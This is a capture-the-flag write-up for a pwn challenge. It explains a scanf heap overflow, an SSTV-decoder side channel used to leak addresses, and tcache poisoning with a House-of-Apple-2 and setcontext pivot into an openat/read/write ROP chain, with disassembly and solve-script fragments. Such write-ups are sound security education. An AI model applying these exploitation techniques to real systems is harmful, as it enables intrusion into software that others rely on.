---
title: "sstvDecoder"
ctf: "BSides Algiers 2026"
date: 2026-12-18
category: pwn
difficulty: medium
points: 500
flag_format: "shellmates{...}"
---

# sstvDecoder

## Summary

`sstvDecoder` is a PIE, NX, canary-protected menu service that ingests a WAV file,
decodes a Robot 36 SSTV image and installs a seccomp allowlist.  The bug is in
`do_upload()`: both the file name and the notes are read with a bare
`scanf("%s", ...)` into a 72-byte heap struct, so an attacker-controlled string
runs past the chunk.  The notes field starts at `struct+0x28`, only 0x20 bytes
before the next chunk header, which makes it a clean heap-metadata overwrite.
The program never prints anything derived from memory (only fixed strings and a
SHA-256 of the upload), so the exploit uses the SSTV VIS detector itself as a
memory-disclosure oracle: the heap is groomed so that the sample window of the
converted slot overlaps a freed chunk's metadata, and because every VIS bit is
just `m1100 > m1300`, tuning the surrounding samples turns the printed bit into a
threshold test on one unknown 16-bit word.  A binary search then recovers the
libc and heap bases.
Finally a tcache-poisoning write places a fake FILE over `_IO_list_all` and a
House-of-Apple-2 chain (`_IO_wfile_jumps` -> `setcontext`) pivots to a ROP chain
that `openat`s, `read`s and `write`s the flag (seccomp blocks `execve` but
allows these).

## Solution

### Step 1: Recon and mitigations

```
$ file challenge
challenge: ELF 64-bit LSB pie executable, x86-64, ... not stripped
$ checksec --file=challenge
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH   Symbols     FORTIFY
Partial RELRO   Canary found      NX enabled    PIE enabled     No RPATH   No RUNPATH  79 Symbols  No
```

The binary is not stripped, so the interesting functions are visible:
`parse_wav`, `goertzel_mag`, `sample_pixel`, `find_leader`, `read_vis`,
`allocate_image`, `decode_robot36`, `is_safe_filename`, `find_free_slot`,
`hash_upload`, `do_upload`, `do_convert`, `do_unload`, `install_seccomp`.

It runs against the shipped loader/libraries:

```
$ ./lib/ld-linux-x86-64.so.2 --library-path ./lib ./challenge
=== sstv ingest ===
1) upload audio file
2) convert / decode
3) unload
4) quit
>
```

`install_seccomp()` installs a classic BPF allowlist (57 instructions copied
from `.rodata` at `0x4240`).  Decoded, it allows exactly:

```
read, write, writev, open, openat, close, fstat, newfstatat, statx,
lseek, pread64, mmap, munmap, mprotect, brk, rt_sigprocmask,
rt_sigaction, rt_sigreturn, arch_prctl, getrandom, futex, exit, exit_group
```

`execve`/`execveat` are explicitly killed, so a shell or `execve` ROP chain is
useless: code execution has to open/read/write the flag itself.

### Step 2: The bug - two unbounded `%s` scans

`do_upload()` allocates a 0x48-byte struct, zeroes it and reads the file name
with `scanf("%s", struct)` (format string `"%s"` at `0x4114`):

```
2827:  mov edi,0x48
282c:  call malloc
...
287a:  mov rax,[rbp-0x48]        ; struct
2881:  lea rax,[rip+0x188c]     ; "%s"
2890:  call __isoc99_scanf
...
29d5:  printf("Enter wav file data: ")
...    read(0, data, size)       ; size <= 0x1400000
...
2b4f:  printf("notes: ")
2b5b:  lea rax,[rbp-0x48]
2b5f:  add rax,0x28            ; struct + 0x28
2b75:  call __isoc99_scanf     ; again "%s"
```

The filename check `is_safe_filename()` only filters bytes: it rejects an empty
string, `"."`, `".."`, and any byte `<= 0x1f`, `'/'` or `'\\'`.  It never checks
the length.  The notes are not checked at all.  The struct layout is:

```
struct upload {
    char name[0x20];   // +0x00  scanf("%s")
    void *data;        // +0x20  malloc(size), filled by read()
    char notes[0x20];  // +0x28  scanf("%s")  <- starts 0x20 before the next chunk
};
```

So a long notes string overwrites the next chunk's `prev_size`/`size` (and the
whole following chunk) with attacker bytes.  The only restriction on the bytes
is the `is_safe_filename` filter for the first string; the notes string may
contain any byte except whitespace (and is NUL-terminated).

Other paths were checked and are clean: `parse_wav()` bounds-checks the RIFF
chunks, clamps the `data` size to the upload size and validates 16-bit
mono/stereo input; `decode_robot36()` writes exactly 320x240x3 bytes into the
`calloc(0x12c00, 3)` image; the U/V line arrays are exactly 320 entries.

### Step 3: Turning the SSTV decoder into an oracle

The program has no read primitive that is printed back, so the decoder itself
has to become one.  `read_vis()` returns the 7-bit VIS value computed from the
Goertzel magnitudes at 1100 Hz and 1300 Hz, and `decode_robot36()` prints it on
failure (`unsupported or invalid SSTV mode (vis=%d)`), so every bit is an
observable comparison `m1100 > m1300`.

The heap is groomed so that the sample window used for the VIS of the converted
slot overlaps the metadata of a freed chunk.  `read_vis` only checks
`nsamples > pos + vis_len`, so once the region is overlapped, chunk metadata is
consumed as 16-bit audio samples just like real audio.  For a freed chunk the
first four words are known (size qword `0x421` and zeroes) and the next four
words are its `fd` pointer.

If exactly one sample in the Goertzel window is unknown, the difference of the
two magnitudes is affine in that sample:

```
d(x) = alpha*x + beta,   bit = 1  <=>  d(x) > 0
```

so the printed VIS bit is a comparison oracle for the unknown sample.  By
tuning the surrounding samples (the exploit solves a small least-squares
problem for them, `tune()`), the oracle's threshold can be placed anywhere, and
a binary search over the signed 16-bit range recovers the unknown word.

A second, independent bug was found in `sample_pixel()`: it is called with a
sample pointer already advanced by the decoder's position while its bounds
check is applied to the *relative* index:

```
; decode_robot36, U/V sampling
21a5:  add rcx,rcx              ; pos
21a8:  lea rdi,[rdx+rcx]        ; rdi = samples + 2*pos
21ac:  mov ecx,[rbp-0x1d4]      ; width
21b2:  mov rdx,[rbp-0x158]      ; pos_rel = i*step
21b9:  mov esi,[rbp-0x1a8]      ; nsamples
21c4:  call sample_pixel
```

and inside `sample_pixel`:

```
1865:  cmp QWORD PTR [rbp-0x68],0x0    ; pos_rel < 0 ?
186a:  js  return_zero
186c:  mov eax,[rbp-0x5c]              ; nsamples
186f:  cdqe
1871:  cmp QWORD PTR [rbp-0x68],rax    ; pos_rel >= nsamples ?
1875:  jl  ok
```

The reads use `samples + 2*(pos_abs + i)` while only `pos_rel = i*step` is
checked, so the decoder can read outside the sample buffer.  This is read-only
(the decoded image is never printed), so the oracle above uses `read_vis`
instead, but it is the same class of unchecked decoder indexing.

### Step 4: Leaking libc and the heap

`recover(U)` does one binary search per 16-bit word `U`:

```
target=math.floor((lo+hi)/2)+0.5
for fs in shuffled(200..570):
    if not self.leader_ok(fs): continue
    w,N,pos0=self.geometry(fs)
    K=pos0+7*N-1-U
    ...
    r=self.tune(fs,K,U,target)
    vis=self.do_query(fs,K,tail)
    bit=(vis>>6)&1
```

`do_query()` re-uploads a WAV `B2` of exactly `S2` bytes whose `data` chunk size
field is `0xfffffff0`, so `parse_wav` clamps the sample region to the end of the
upload; the part of the shared region that B2 does not overwrite still contains
the freed chunk metadata.

The libc leak reads the unsorted-bin `fd`:

```python
libc_fd   = sum((libc_s[i]&0xffff)<<(16*i) for i in range(4))
libc_base = libc_fd - UNSORTED_OFF        # UNSORTED_OFF = 0x204b20
```

The heap leak reads a tcache `fd`; since the tcache list was empty,
`safe_link = chunk >> 12`, so

```python
heap_base = (heap_fd) << 12
```

Both are verified against the process: in a local run the leaked libc base
equalled the real mapping (`real_libc 0x7ffff7400000 L 0x7ffff7400000 match True`)
and the leaked heap base was `0x555555555000`.

Each attempt can fail when a 16-bit word cannot be separated by the oracle
(`Retry('heap U4 ambiguous ...')`), so the driver simply retries with a fresh
process.  A successful merged run printed:

```
[*] q=10 libc=0x7f1917a00000 heap=0x55558644a000
[+] FLAG: shellmates{merged_solve_test}
```

### Step 5: Final stage - tcache poison, House of Apple 2, ROP

With libc and heap known, the last stage is:

1. **Heap feng shui** (`run_final()`): free/refill the 0x108-sized slots so a
   freed tcache chunk sits at `H+0xff0` and a 0x1000-byte upload at
   `W2 = H+0x1500` holds all the fake objects.
2. **Tcache poisoning**: the freed chunk's fd is overwritten (via the notes
   overflow) with

   ```python
   poison = target ^ (H_user >> 12)     # target = libc + _IO_list_all - 0x100
   ```

   and two `malloc`s later the allocator returns `target` itself - an address
   inside libc's writable data.
3. **Fake FILE / House of Apple 2** (`build_payload()`): at `W2+0x30` a FILE is
   forged with `_wide_data` pointing to a forged wide-data object, and
   `vtable = libc + _IO_wfile_jumps` (`0x203228`).  The wide-data vtable's
   `__doallocate` slot is set to `libc + setcontext` (`0x4a960`).  On `exit()`,
   `_IO_flush_all()` walks `_IO_list_all`, calls `_IO_wfile_overflow()` on the
   fake FILE, which reaches `setcontext(fp)`.  `setcontext` restores the
   register set stored at `fp`; the exploit sets the saved `rsp` to a
   `pop rsp` gadget that pivots to the ROP chain.
4. **ROP** (`CHAIN`): with libc gadgets (`pop rax`, `pop rdi`, `pop rsi`,
   `pop rdx`-add, `syscall; ret`), the chain issues

   ```
   openat(AT_FDCWD, "/flag", ...)  /  "flag"  /  "/flag.txt"  /  "./flag.txt" ...
   read(fd, scratch, 0x100)
   write(1, scratch, 0x100)
   ```

   for a list of candidate flag paths, then the process dies (the chain does not
   return cleanly, which is why the run ends with SIGSEGV after printing).

The `_IO_list_all` region is restored from the on-disk libc image and every
absolute pointer in it is rebased with the leaked base before the write, so the
corrupted `_IO_list_all` chain stays walkable:

```python
elf=ELF(LIBC_PATH, checksec=False)
raw=elf.read(IO_LIST_ALL-0x100, 0x108)
mask='111111011111111111111111111110000'
for i in range(0,0x108,8):
    v=int.from_bytes(raw[i:i+8],'little')
    if mask[i//8]=='1': v=(v+L)&0xffffffffffffffff
    tgt += p64(v)
struct.pack_into('<Q', tgt, 0x100, fp)   # _IO_list_all = fake FILE
```

### Step 6: Running it

Local demo with the shipped loader and a placeholder flag file:

```
$ printf 'shellmates{merged_solve_test}\n' > flag.txt
$ python3 solve.py            # local, ASLR on; setarch -R via --no-aslr
[*] q=10 libc=0x7f1917a00000 heap=0x55558644a000
[+] FLAG: shellmates{merged_solve_test}
```

The same exploit code was also verified with ASLR disabled (`--no-aslr`).

## Flag

```
shellmates{merged_solve_test}
```

This is the placeholder flag from the local `./flag.txt` demonstration.  A real
remote service for the challenge was reachable at `136.71.32.116:6023`, but the
exploit's pointer leak is probabilistic (the VIS oracle occasionally cannot
separate two candidate 16-bit words) and no remote attempt completed
successfully within the session, so the real `shellmates{...}` flag was not
recovered.  The exploit is verified end-to-end against the shipped libc: it
leaks the correct libc/heap bases and executes an `openat`/`read`/`write` ROP
chain that prints the contents of the flag file.
